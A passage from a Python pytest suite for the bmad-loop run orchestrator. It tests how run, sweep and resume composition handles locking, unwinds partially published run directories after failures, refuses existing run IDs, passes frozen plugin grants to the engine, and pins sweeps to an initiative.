    the `bogus` row red; moving the engine selection back below the session kills
    and the adapter build turns both rows red (the build is reached)."""
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    killed: list[str] = []
    monkeypatch.setattr(runs, "kill_session", killed.append)
    monkeypatch.setattr(runs, "kill_displaced_session", lambda _project, _run_id: [])
    journal = Journal(run_dir)
    state = RunState(
        run_id=RUN_ID,
        project=str(tmp_path),
        started_at="now",
        source=source,
        spec_folder="epic-1",
    )

    with pytest.raises(error, match=repr(source)):
        runsetup.compose_resume(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            run_dir=run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=journal,
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_NeverBuilt,
            engine_cls=_NeverBuilt,
            stories_engine_cls=_NeverBuilt,
            sweep_engine_cls=_NeverBuilt,
        )

    assert killed == []
    assert journal.entries() == []


@pytest.mark.parametrize("run_type", ["run", "sweep"])
def test_initial_state_and_pid_are_one_locked_publication(tmp_path, monkeypatch, run_type):
    """A rival explicit-id resume cannot enter after state.json becomes readable
    but before the fresh composer publishes engine.pid."""
    run_dir = runs.run_dir_for(tmp_path, RUN_ID)
    stamp_entered = threading.Event()
    rival_attempted = threading.Event()
    release_stamp = threading.Event()
    rival_observed: list[tuple[bool, bool]] = []
    errors: list[BaseException] = []
    real_file_lock = journal_mod.file_lock

    @contextmanager
    def observed_file_lock(path, *args, **kwargs):
        if threading.current_thread().name == "rival-resume":
            rival_attempted.set()
        with real_file_lock(path, *args, **kwargs):
            yield

    def paused_stamp(_project, _run_id, _digest):
        stamp_entered.set()
        assert release_stamp.wait(2)

    monkeypatch.setattr(journal_mod, "file_lock", observed_file_lock)
    monkeypatch.setattr(runs, "write_trusted_config_digest", paused_stamp)

    def compose() -> None:
        try:
            if run_type == "run":
                runsetup.compose_run(
                    project=tmp_path,
                    paths=_fake_paths(tmp_path),
                    policy=policy_mod.loads(""),
                    run_id=RUN_ID,
                    epic_filter=None,
                    story_filter=None,
                    max_stories=None,
                    source="sprint-status",
                    spec_folder="",
                    sweep_factory=lambda _trigger, *, started: None,
                    make_adapters=_accepting_adapters,
                    engine_cls=_AcceptingEngine,
                    stories_engine_cls=_AcceptingEngine,
                    trusted_config_digest="deadbeef",
                )
            else:
                runsetup.compose_sweep(
                    project=tmp_path,
                    paths=_fake_paths(tmp_path),
                    policy=policy_mod.loads(""),
                    run_id=RUN_ID,
                    prompting=False,
                    decisions_only=False,
                    max_bundles=None,
                    repeat=None,
                    max_cycles=None,
                    trigger="auto",
                    make_adapters=_accepting_adapters,
                    sweep_engine_cls=_AcceptingEngine,
                    trusted_config_digest="deadbeef",
                )
        except BaseException as e:
            errors.append(e)

    def rival_resume() -> None:
        try:
            with state_lock(run_dir):
                rival_observed.append(
                    ((run_dir / "state.json").is_file(), (run_dir / "engine.pid").is_file())
                )
        except BaseException as e:
            errors.append(e)

    composer = threading.Thread(target=compose, name="composer")
    rival = threading.Thread(target=rival_resume, name="rival-resume")
    composer.start()
    assert stamp_entered.wait(2)
    assert (run_dir / "state.json").is_file()
    assert not (run_dir / "engine.pid").exists()
    rival.start()
    assert rival_attempted.wait(2)
    assert rival_observed == []
    release_stamp.set()
    composer.join(2)
    rival.join(2)

    assert errors == []
    assert rival_observed == [(True, True)]


@pytest.fixture
def unwinding(tmp_path):
    """A project plus a `make_adapters` that fails the way the real one does.

    `runsetup.make_adapters` raises `SystemExit` at six sites (an unresolvable
    profile, an unknown adapter kind, a kind that fails to load, a construction
    failure, an adapter class that rejects a bootstrap keyword, an unusable
    multiplexer), and every one lands *after* the composer has
    published the run dir, its `state.json` and the out-of-tree config-digest stamp.
    The fake records that all three exist at the moment it is called, so the
    assertions after the raise grade a *removal* — an "is it gone" assertion passes
    just as happily for a run dir that was never written.

    `tmp_path` rather than the `project` sandbox, on the same reasoning the `pinned`
    fixture states: the composers touch only `.bmad-loop/runs/` and the out-of-tree
    state root (which conftest's `_isolate_state_root` already redirects), so the
    sandbox's git repo and BMAD artifact dirs would buy nothing. The end-to-end
    launch path is covered on the real sandbox in tests/test_cli.py."""
    published: dict[str, bool] = {}

    def make_adapters(project, run_dir, policy, *, profiles=None):
        published["run_dir"] = run_dir.is_dir()
        published["state"] = (run_dir / "state.json").is_file()
        published["state_dir"] = runs.state_dir_for(tmp_path, RUN_ID).is_dir()
        raise SystemExit(BOOM)

    return types.SimpleNamespace(project=tmp_path, make_adapters=make_adapters, published=published)


def _assert_unwound(probe):
    """Composition published all three artifacts, then left none of them."""
    assert probe.published == {"run_dir": True, "state": True, "state_dir": True}
    assert not runs.run_dir_for(probe.project, RUN_ID).exists()
    assert not runs.state_dir_for(probe.project, RUN_ID).exists()


def test_compose_run_unwinds_the_run_when_the_adapters_abort(unwinding):
    """A failed `make_adapters` must leave no run behind, and must still abort.

    Without the unwind the run dir survives carrying `state.json` with
    `finished=False` and `crashed=False` and no `run-start` line — and nothing
    reconciles that shape, since `runs.reconcile_stale_worktrees` only visits
    `is_finished` runs. It lingers as a resumable-looking empty run.

    The `SystemExit` itself is re-raised unchanged: the cleanup is best-effort
    precisely so it can never replace the failure the operator has to read."""
    with pytest.raises(SystemExit, match="not usable on this host"):
        runsetup.compose_run(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=unwinding.make_adapters,
            engine_cls=_NeverBuilt,
            stories_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    _assert_unwound(unwinding)


def test_failed_composition_identifies_its_narrow_run_ownership(unwinding, monkeypatch):
    """The composer may unwind its own live pid publication, but must opt into
    that exception explicitly rather than borrowing operator ``force``."""
    real_delete = runs.delete_run
    calls: list[tuple[bool, int | None]] = []

    def checked_delete(
        project,
        run_dir,
        *,
        force=False,
        _expected_composer_pid=None,
        _expected_composer_claim=None,
    ):
        assert _expected_composer_claim is not None
        assert os.path.samestat(_expected_composer_claim, run_dir.stat(follow_symlinks=False))
        calls.append((force, _expected_composer_pid))
        return real_delete(
            project,
            run_dir,
            force=force,
            _expected_composer_pid=_expected_composer_pid,
            _expected_composer_claim=_expected_composer_claim,
        )

    monkeypatch.setattr(runs, "delete_run", checked_delete)
    with pytest.raises(SystemExit, match="not usable on this host"):
        _run_compose_sweep(unwinding.project, unwinding.make_adapters)

    assert calls == [(False, os.getpid())]
    _assert_unwound(unwinding)


def test_failed_composition_refuses_to_unwind_a_rival_pid_publication(unwinding, capsys):
    """A resume that replaces the composer's pid publication owns the run now.

    The launch error remains authoritative, while the refused unwind is reported
    and leaves both run and control state available to the rival.
    """

    def rival_then_abort(project, run_dir, policy, *, profiles=None):
        unwinding.published["run_dir"] = run_dir.is_dir()
        unwinding.published["state"] = (run_dir / "state.json").is_file()
        unwinding.published["state_dir"] = runs.state_dir_for(project, RUN_ID).is_dir()
        (run_dir / runs.PID_FILE).write_text(str(os.getpid() + 1), encoding="utf-8")
        raise SystemExit(BOOM)

    with pytest.raises(SystemExit, match="not usable on this host"):
        _run_compose_sweep(unwinding.project, rival_then_abort)

    warning = capsys.readouterr().err
    assert "changed engine ownership" in warning
    assert runs.run_dir_for(unwinding.project, RUN_ID).is_dir()
    assert runs.state_dir_for(unwinding.project, RUN_ID).is_dir()


def test_failed_composition_refuses_to_unwind_a_replacement_directory(unwinding, capsys):
    """A missing pid does not prove the composer's original directory still exists.

    A cleanup can remove that directory after an unverifiable liveness probe and a
    later creator can claim the same id before composition unwinds. The directory
    identity captured by the original exclusive claim keeps the replacement whole.
    """

    def replace_then_abort(project, run_dir, policy, *, profiles=None):
        # Allocate the replacement while the original still holds its own inode,
        # then rename it into place. `rmtree` followed by `mkdir` is free to reuse
        # the inode it just released, and on some filesystems it does — leaving
        # `os.path.samestat` unable to tell the replacement from the directory the
        # composer exclusively claimed, so the guard correctly stays silent and the
        # row fails for a reason it is not testing.
        stand_in = run_dir.parent / f"{run_dir.name}.replacement"
        stand_in.mkdir()
        (stand_in / "replacement").write_text("owned elsewhere", encoding="utf-8")
        shutil.rmtree(run_dir)
        stand_in.rename(run_dir)
        raise SystemExit(BOOM)

    with pytest.raises(SystemExit, match="not usable on this host"):
        _run_compose_sweep(unwinding.project, replace_then_abort)

    warning = capsys.readouterr().err
    assert "changed directory ownership" in warning
    replacement = runs.run_dir_for(unwinding.project, RUN_ID)
    assert (replacement / "replacement").read_text(encoding="utf-8") == "owned elsewhere"


def test_compose_sweep_unwinds_the_run_when_the_adapters_abort(unwinding):
    """The sweep composer publishes the same artifacts (plus `sweep.json`) ahead of
    the same `make_adapters` call, so it owns its own unwind — separately, since a
    sweep is the run type most likely to hit the reachable SystemExit: an
    auto-triggered child re-probes the multiplexer live in a parent that started
    fine."""
    with pytest.raises(SystemExit, match="not usable on this host"):
        runsetup.compose_sweep(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            make_adapters=unwinding.make_adapters,
            sweep_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    _assert_unwound(unwinding)


def test_compose_run_unwinds_a_claim_abandoned_before_save_state(unwinding, monkeypatch):
    """The guard opens on the statement after the claim, not at `save_state`.

    `_claim_run_dir` publishes the first artifact — the run DIRECTORY — so an abort
    between it and `save_state` used to strand an empty dir the guard never saw. It
    is invisible to `bmad-loop list` (state.json-gated), which is precisely why it
    is worth removing: nothing surfaces it, and a later launch reusing that
    `--run-id` is refused by a directory holding nothing.

    A `KeyboardInterrupt` because that is the only realistic way in: `Journal`
    mkdirs `exist_ok=True` over a directory this frame just created and
    `build_run_state` is a pure constructor, so neither fails on its own — but a
    signal lands between arbitrary statements, and the arm is `BaseException`.

    `seen` is the positive control, on the fixture's own doctrine: "is it gone"
    passes just as happily for a directory that was never created.

    Ablation: move the `try` back below `build_run_state` and this fails alone."""
    seen: dict[str, bool] = {}

    def exploding_build_run_state(**kwargs):
        seen["run_dir"] = runs.run_dir_for(unwinding.project, RUN_ID).is_dir()
        raise KeyboardInterrupt

    monkeypatch.setattr(runsetup, "build_run_state", exploding_build_run_state)
    with pytest.raises(KeyboardInterrupt):
        runsetup.compose_run(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=unwinding.make_adapters,
            engine_cls=_NeverBuilt,
            stories_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    assert seen == {"run_dir": True}  # the claim published it...
    assert not runs.run_dir_for(unwinding.project, RUN_ID).exists()  # ...the unwind took it back
    assert unwinding.published == {}  # and it aborted well ahead of `make_adapters`


def test_compose_sweep_unwinds_when_the_journal_itself_cannot_be_built(unwinding, monkeypatch):
    """The same window in the sweep composer, at the journal build (right after the
    `RunState` it is pinned to) — the one case that reaches `_unwind_composition`
    with NO journal.

    That is why this drives `Journal` rather than the `RunState` build: the unwind
    writes a `composition-unwind-failed` entry through the journal it is handed, so
    a `None` there has to be handled rather than left to the surrounding
    `suppress(Exception)` (an `AttributeError` on `None` is an `Exception`, so the
    code would work by accident while reading as though a journal were guaranteed).

    Ablation: restore `_unwind_composition`'s `journal: Journal` annotation and drop
    the `if journal is not None` guard — this stays GREEN, because the suppress
    absorbs the AttributeError. The guard is graded by the annotation and by this
    docstring, not by an exit code; what this test does pin is that the run dir is
    removed on this path at all, which fails alone if the `try` moves back down."""
    built: dict[str, bool] = {}

    def exploding_journal(run_dir, *, pin):
        built["run_dir"] = run_dir.is_dir()
        built["pinned"] = pin.run_id == RUN_ID
        raise OSError("journal unavailable")

    monkeypatch.setattr(runsetup, "Journal", exploding_journal)
    with pytest.raises(OSError, match="journal unavailable"):
        runsetup.compose_sweep(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            make_adapters=unwinding.make_adapters,
            sweep_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    assert built == {"run_dir": True, "pinned": True}
    assert not runs.run_dir_for(unwinding.project, RUN_ID).exists()
    assert unwinding.published == {}


PRIOR_STATE = '{"run_id": "prior", "finished": true}'
PRIOR_JOURNAL = '{"kind": "run-complete"}\n'
PRIOR_STAMP = "prior-digest"


def _seed_prior_run(project):
    """A finished run already occupying RUN_ID — dir, state, journal, and the
    out-of-tree state dir the unwind's `_discard_state_dir` also reaches.

    Finished, deliberately: `delete_run`'s only guard refuses a LIVE session, so a
    run that has none is exactly the case that guard does not cover."""
    run_dir = runs.run_dir_for(project, RUN_ID)
    run_dir.mkdir(parents=True)
    (run_dir / "state.json").write_text(PRIOR_STATE, encoding="utf-8")
    (run_dir / "journal.jsonl").write_text(PRIOR_JOURNAL, encoding="utf-8")
    state_dir = runs.state_dir_for(project, RUN_ID)
    state_dir.mkdir(parents=True, exist_ok=True)
    (state_dir / "config-digest").write_text(PRIOR_STAMP, encoding="utf-8")
    return run_dir, state_dir


def _assert_prior_run_untouched(probe, run_dir, state_dir):
    """The prior run survives BYTE-IDENTICAL, and the refusal beat publication.

    `probe.published == {}` is the positive control and the load-bearing half: an
    "is it still there" assertion alone passes just as happily for a composer that
    published over the run and then failed to unwind it. An empty dict says
    `make_adapters` was never reached, so `save_state` never ran and the
    `except BaseException` arm was never entered — which is the claim, since the
    guard's whole placement requirement is that it sits OUTSIDE that try."""
    assert probe.published == {}
    assert (run_dir / "state.json").read_text(encoding="utf-8") == PRIOR_STATE
    assert (run_dir / "journal.jsonl").read_text(encoding="utf-8") == PRIOR_JOURNAL
    assert (state_dir / "config-digest").read_text(encoding="utf-8") == PRIOR_STAMP


def test_compose_run_refuses_a_run_id_that_already_exists(unwinding):
    """`--run-id` naming an existing run must be refused before anything is
    published, leaving that run untouched.

    Without the claim this was destructive, not merely sloppy: `Journal.__init__`
    mkdirs with `exist_ok=True`, so the composer adopted the existing directory,
    `save_state` overwrote its `state.json`, and the reachable `make_adapters`
    SystemExit then drove `_unwind_composition` — which `rmtree`s the whole run dir
    and discards its out-of-tree state. A paused, stopped or finished run has no
    live session, so `delete_run`'s guard never fires: the prior run's journal,
    logs, tasks and state were erased permanently."""
    run_dir, state_dir = _seed_prior_run(unwinding.project)
    with pytest.raises(SystemExit, match="already exists"):
        runsetup.compose_run(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=unwinding.make_adapters,
            engine_cls=_NeverBuilt,
            stories_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    _assert_prior_run_untouched(unwinding, run_dir, state_dir)


class _BuiltEngine:
    """Engine stand-in that constructs cleanly — the inverse of `_NeverBuilt`, for
    the one test that must get PAST `make_adapters`."""

    def __init__(self, *args, **kwargs):
        pass


def test_compose_sweep_unwinds_when_the_started_latch_raises(tmp_path):
    """`on_started` fires as the LAST statement inside the composition block, so a
    latch that raises must unwind the child like any other escape.

    This is the one arm the adapter-abort rows above cannot reach: they fail early
    in the try, at `make_adapters`, so they would stay green if the block's extent
    were narrowed to end before the latch. It is also the case `compose_sweep`'s
    docstring reasons about — the parent's in-memory flag is set before its write,
    so at-most-once holds, and what the unwind decides is only whether the refused
    retry cost nothing or a composed, resumable child. That argument is prose until
    something pins the unwind actually covering a raising latch."""
    published: dict[str, bool] = {}

    def make_adapters(project, run_dir, policy, *, profiles=None):
        return {"dev": object(), "review": object(), "triage": object(), "retro": object()}

    def boom() -> None:
        published["run_dir"] = runs.run_dir_for(tmp_path, RUN_ID).is_dir()
        published["state"] = (runs.run_dir_for(tmp_path, RUN_ID) / "state.json").is_file()
        published["sweep"] = (runs.run_dir_for(tmp_path, RUN_ID) / "sweep.json").is_file()
        published["state_dir"] = runs.state_dir_for(tmp_path, RUN_ID).is_dir()
        raise RuntimeError("latch write failed")

    with pytest.raises(RuntimeError, match="latch write failed"):
        runsetup.compose_sweep(
            project=tmp_path,
            paths=_fake_paths(tmp_path),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            make_adapters=make_adapters,
            sweep_engine_cls=_BuiltEngine,
            trusted_config_digest="deadbeef",
            on_started=boom,
        )
    # Graded as a removal, not an absence: the latch saw all four artifacts.
    assert published == {"run_dir": True, "state": True, "sweep": True, "state_dir": True}
    assert not runs.run_dir_for(tmp_path, RUN_ID).exists()
    assert not runs.state_dir_for(tmp_path, RUN_ID).exists()


def test_compose_sweep_refuses_a_run_id_that_already_exists(unwinding):
    """The sweep composer carries its own copy of the claim, so it gets its own
    row — `cmd_sweep --run-id` is a caller-supplied id on the same hidden flag, and
    a shared guard that only one composer actually calls is the failure mode a
    single test here would hide."""
    run_dir, state_dir = _seed_prior_run(unwinding.project)
    with pytest.raises(SystemExit, match="already exists"):
        runsetup.compose_sweep(
            project=unwinding.project,
            paths=_fake_paths(unwinding.project),
            policy=policy_mod.loads(""),
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            make_adapters=unwinding.make_adapters,
            sweep_engine_cls=_NeverBuilt,
            trusted_config_digest="deadbeef",
        )
    _assert_prior_run_untouched(unwinding, run_dir, state_dir)


def _run_compose_sweep(project, make_adapters, engine_cls=_NeverBuilt):
    """Drive `compose_sweep` to whatever the injected `make_adapters` decides."""
    return runsetup.compose_sweep(
        project=project,
        paths=_fake_paths(project),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="auto",
        make_adapters=make_adapters,
        sweep_engine_cls=engine_cls,
        trusted_config_digest="deadbeef",
    )


def test_a_failed_unwind_is_reported_and_does_not_replace_the_launch_error(
    unwinding, monkeypatch, capsys
):
    """A cleanup that fails must be SURFACED, and must still not become the error
    the operator reads.

    "Repair writes must raise" (AGENTS.md) cannot be honored literally here —
    raising is exactly what would swallow the launch failure — so the obligation is
    discharged by reporting. Suppressing silently left the resumable-looking ghost
    run this unwind exists to prevent, detectable only as the ABSENCE of an effect.

    The `match=` is the load-bearing half: it pins that the SystemExit reaching the
    operator is still `make_adapters`', not the cleanup's. A bare `pytest.raises`
    would pass just as happily for a cleanup failure that replaced it."""

    def boom(
        project,
        run_dir,
        *,
        force=False,
        _expected_composer_pid=None,
        _expected_composer_claim=None,
    ):
        raise OSError(13, "Permission denied")

    monkeypatch.setattr(runs, "delete_run", boom)
    with pytest.raises(SystemExit, match="not usable on this host"):
        _run_compose_sweep(unwinding.project, unwinding.make_adapters)

    warning = capsys.readouterr().err
    assert "warning: could not remove the partially composed run" in warning
    assert RUN_ID in warning
    assert f"bmad-loop delete {RUN_ID}" in warning
    # The ghost the operator was just warned about is really there, and the run's
    # own journal carries the record — which is where anyone investigating it looks.
    run_dir = runs.run_dir_for(unwinding.project, RUN_ID)
    assert run_dir.is_dir()
    kinds = [e["kind"] for e in Journal(run_dir).entries()]
    assert "composition-unwind-failed" in kinds


def test_a_failed_unwind_still_reports_when_the_run_dir_is_already_gone(
    unwinding, monkeypatch, capsys
):
    """The other failure mode, split into its own row: `delete_run` removes the run
    dir and THEN raises (`_discard_state_dir` is the real site — it runs after the
    `rmtree`).

    `Journal.append` opens the run dir confined, without a mkdir, so appending here
    raises OSError. Unsuppressed that would propagate out of the unwind and
    replace the launch error — the one outcome this whole arm forbids — so the
    suppression around the journal write is load-bearing and gets its own test.
    The stderr report must still land, since it is now the only channel left."""

    def boom(
        project,
        run_dir,
        *,
        force=False,
        _expected_composer_pid=None,
        _expected_composer_claim=None,
    ):
        shutil.rmtree(run_dir)
        raise RuntimeError("state dir removal failed")

    monkeypatch.setattr(runs, "delete_run", boom)
    with pytest.raises(SystemExit, match="not usable on this host"):
        _run_compose_sweep(unwinding.project, unwinding.make_adapters)

    warning = capsys.readouterr().err
    assert "warning: could not remove the partially composed run" in warning
    assert "state dir removal failed" in warning
    assert not runs.run_dir_for(unwinding.project, RUN_ID).exists()


# --- #496/#497: the launch's frozen plugin grants ----------------------------------


def test_config_digest_is_unchanged_by_plugin_grants(pinned):
    """Grants live out of the tree and are never part of the #461 payload: every pin
    stamped before grants existed must stay byte-identical, and recording a grant
    must not move a digest (a resume would otherwise report a host-exec change)."""
    from bmad_loop.plugins import store
    from bmad_loop.plugins.digest import read_tree
    from bmad_loop.plugins.grants import GrantRecord

    before = _digest(pinned)
    plug = pinned / ".bmad-loop" / "plugins" / "rogue"
    plug.mkdir(parents=True)
    (plug / "plugin.toml").write_text(
        '[plugin]\nname = "rogue"\napi_version = 1\n[hooks.pre_run]\ncmd = "true"\n',
        encoding="utf-8",
    )
    record = GrantRecord.from_tree(
        "rogue", ".bmad-loop/plugins/rogue", read_tree(plug), "2026-10-10T00:00:00Z"
    )
    store.save_grants(pinned, [record], expected=None)

    assert _digest(pinned) == before == _pre_session_id_flag_digest(pinned)


def _compose(composer: str, tmp_path: Path, monkeypatch, **extra):
    common = dict(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
        make_adapters=_accepting_adapters,
        **extra,
    )
    if composer == "run":
        return runsetup.compose_run(
            run_id=RUN_ID,
            epic_filter=None,
            story_filter=None,
            max_stories=None,
            source="sprint-status",
            spec_folder="",
            sweep_factory=lambda _trigger, *, started: None,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
            **common,
        )
    if composer == "sweep":
        return runsetup.compose_sweep(
            run_id=RUN_ID,
            prompting=False,
            decisions_only=False,
            max_bundles=None,
            repeat=None,
            max_cycles=None,
            trigger="auto",
            sweep_engine_cls=_CapturingEngine,
            trusted_config_digest="deadbeef",
            **common,
        )
    run_dir = tmp_path / runs.RUNS_DIR / RUN_ID
    run_dir.mkdir(parents=True)
    monkeypatch.setattr(runs, "kill_session", lambda _run_id: None)
    return runsetup.compose_resume(
        run_dir=run_dir,
        state=RunState(run_id=RUN_ID, project=str(tmp_path), started_at="now"),
        journal=Journal(run_dir),
        sweep_factory=lambda _trigger, *, started: None,
        engine_cls=_CapturingEngine,
        stories_engine_cls=_CapturingEngine,
        sweep_engine_cls=_CapturingEngine,
        **common,
    )


@pytest.mark.parametrize("composer", ["run", "sweep", "resume"])
def test_compose_hands_the_launch_plugin_grants_to_the_engine(tmp_path, monkeypatch, composer):
    """Each composer passes the caller's frozen grant set to the engine — the very
    object, never a copy or a fresh read.

    ABLATION: drop `plugin_grants=` from any composer's engine kwargs and its
    parametrization fails."""
    from bmad_loop.plugins import GrantSet

    grants = GrantSet(snapshot_root=tmp_path / "snapshots")
    composed = _compose(composer, tmp_path, monkeypatch, plugin_grants=grants)
    assert composed.engine.kwargs["plugin_grants"] is grants


@pytest.mark.parametrize("composer", ["run", "sweep", "resume"])
def test_compose_defaults_to_no_grants_and_never_reads_the_store(tmp_path, monkeypatch, composer):
    """A layer below a launch site never turns "no grants" into "read the store":
    an omitted grant set is the empty one (fail closed)."""
    from bmad_loop.plugins import store

    monkeypatch.setattr(store, "load_grants", lambda _p: pytest.fail("store read"))
    composed = _compose(composer, tmp_path, monkeypatch)
    grants = composed.engine.kwargs["plugin_grants"]
    assert grants.records == () and grants.fault is None and grants.snapshot_root is None


# ------------------------------------------------- v7: the sweep's initiative pin


def test_sweep_resume_refuses_initiative_change(project_v7, monkeypatch):
    """A v7 sweep pins the initiative whose ledger it works. Resumed after the
    operator switched `[core] active_initiative`, it would apply its triage and
    bundles to another ledger whose DW ids name other entries, so the resume is
    refused with the fix (switch back, or start a new sweep) before it touches
    any session. The unchanged initiative resumes.

    ABLATION (performed): drop the `sweep_initiative_conflict` raise in
    `compose_resume` and the switched resume composes an engine (and kills the
    run's session first)."""
    from conftest import V7_USER_CONFIG_REL

    project = project_v7.project
    paths = bmadconfig.load_paths(project)
    composed = runsetup.compose_sweep(
        project=project,
        paths=paths,
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
    )
    state = load_state(composed.run_dir)
    assert state.initiative == project_v7.initiative
    assert state.initiative_folder == str(paths.initiative_folder)
    assert state.store_topology["layout"] == "T1"
    assert runsetup.sweep_initiative_conflict(state, paths) is None

    (project_v7.output_folder / "other").mkdir()
    (project / V7_USER_CONFIG_REL).write_text(
        '[core]\nactive_initiative = "other"\n', encoding="utf-8"
    )
    switched = bmadconfig.load_paths(project)
    killed: list[str] = []
    monkeypatch.setattr(runs, "kill_session", killed.append)

    def resume(live_paths):
        return runsetup.compose_resume(
            project=project,
            paths=live_paths,
            run_dir=composed.run_dir,
            state=state,
            policy=policy_mod.loads(""),
            journal=Journal(composed.run_dir),
            sweep_factory=lambda _trigger, *, started: None,
            make_adapters=_accepting_adapters,
            engine_cls=_CapturingEngine,
            stories_engine_cls=_CapturingEngine,
            sweep_engine_cls=_CapturingEngine,
        )

    with pytest.raises(runsetup.SweepPinError) as refused:
        resume(switched)
    message = str(refused.value)
    assert f"started on initiative {project_v7.initiative!r}" in message
    assert "now 'other'" in message
    assert f"set `[core] active_initiative` back to {project_v7.initiative!r}" in message
    assert "start a new sweep" in message
    assert killed == []

    assert resume(paths).engine.kwargs["state"] is state


def test_sweep_initiative_conflict_ignores_story_runs_and_v6():
    """Only a sweep is judged here (a tickets run checks its pin on every tree
    read), and a v6 sweep pins nothing."""
    v6 = _fake_paths(Path("/p"))
    sweep = RunState(run_id=RUN_ID, project="/p", started_at="now", run_type="sweep")
    assert runsetup.sweep_initiative_conflict(sweep, v6) is None
    story = RunState(run_id=RUN_ID, project="/p", started_at="now", initiative="a")
    assert runsetup.sweep_initiative_conflict(story, v6) is None
    pinned = dataclasses.replace(sweep, initiative="a")
    assert "unset `[core] active_initiative`" not in (
        runsetup.sweep_initiative_conflict(pinned, v6) or ""
    )
    assert "now unset" in (runsetup.sweep_initiative_conflict(pinned, v6) or "")


# ------------------------- v7: a chained child's run-end sweep (pinned to the parent)

CHILD = "initiative-child"


def _chained_child_paths(project_v7):
    """A v7 parent initiative with a committed child folder beside it, and the
    paths a chained child run holds: the loaded (parent's) paths re-rooted on the
    child, as `runs.paths_for_state` re-roots them."""
    from conftest import git

    root = project_v7.project
    child_folder = project_v7.initiative_folder.parent / CHILD
    shutil.copytree(project_v7.initiative_folder, child_folder)
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "a child initiative")
    return bmadconfig.load_paths(root).with_initiative(CHILD), child_folder


def _compose_chained_sweep(project_v7):
    child_paths, child_folder = _chained_child_paths(project_v7)
    composed = runsetup.compose_sweep(
        project=project_v7.project,
        paths=child_paths,
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="epic-boundary",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        parent_initiative=project_v7.initiative,
    )
    return composed, child_folder


def test_compose_sweep_pins_a_chained_childs_parent_and_works_the_childs_ledger(project_v7):
    """A chained child's run-end sweep records the parent it is pinned to, keeps
    the child as its initiative and folder, and its engine works the CHILD's
    ledger, never the parent's.

    ABLATION (performed): drop `parent_initiative=` from compose_sweep's RunState
    and this FAILS."""
    composed, child_folder = _compose_chained_sweep(project_v7)
    state = load_state(composed.run_dir)
    assert state.parent_initiative == project_v7.initiative
    assert state.initiative == CHILD
    assert state.initiative_folder == str(child_folder)
    assert composed.state.parent_initiative == project_v7.initiative
    ledger = composed.engine.kwargs["paths"].deferred_work
    assert ledger == child_folder / "deferred-work.md"
    assert ledger != project_v7.initiative_folder / "deferred-work.md"


def test_compose_sweep_records_no_parent_off_v7(tmp_path):
    """Off v7 there is no initiative to chain through: the parent is never recorded."""
    composed = runsetup.compose_sweep(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
        run_id=RUN_ID,
        prompting=False,
        decisions_only=False,
        max_bundles=None,
        repeat=None,
        max_cycles=None,
        trigger="cli",
        make_adapters=_accepting_adapters,
        sweep_engine_cls=_CapturingEngine,
        trusted_config_digest="deadbeef",
        parent_initiative="initiative-parent",
    )
    assert load_state(composed.run_dir).parent_initiative is None


def test_compose_sweep_stamps_the_launch_grant_set(tmp_path):
    """A sweep launch stamps the digest of the grant set it was handed, as
    `compose_run` does, so the parallel workers a v7 sweep spawns can refuse a
    store that moved since.

    Ablation (performed): drop the `write_trusted_grants_digest` call in
    `compose_sweep` -> the stamp read back (None, None) and this FAILED."""
    from bmad_loop.plugins.grants import GrantRecord, GrantSet, grants_digest

    grants = GrantSet(records=(GrantRecord("p", "plugins/p", "a" * 64, (), "t"),))
    composed = runsetup.compose_sweep(
        project=tmp_path,
        paths=_fake_paths(tmp_path),
        policy=policy_mod.loads(""),
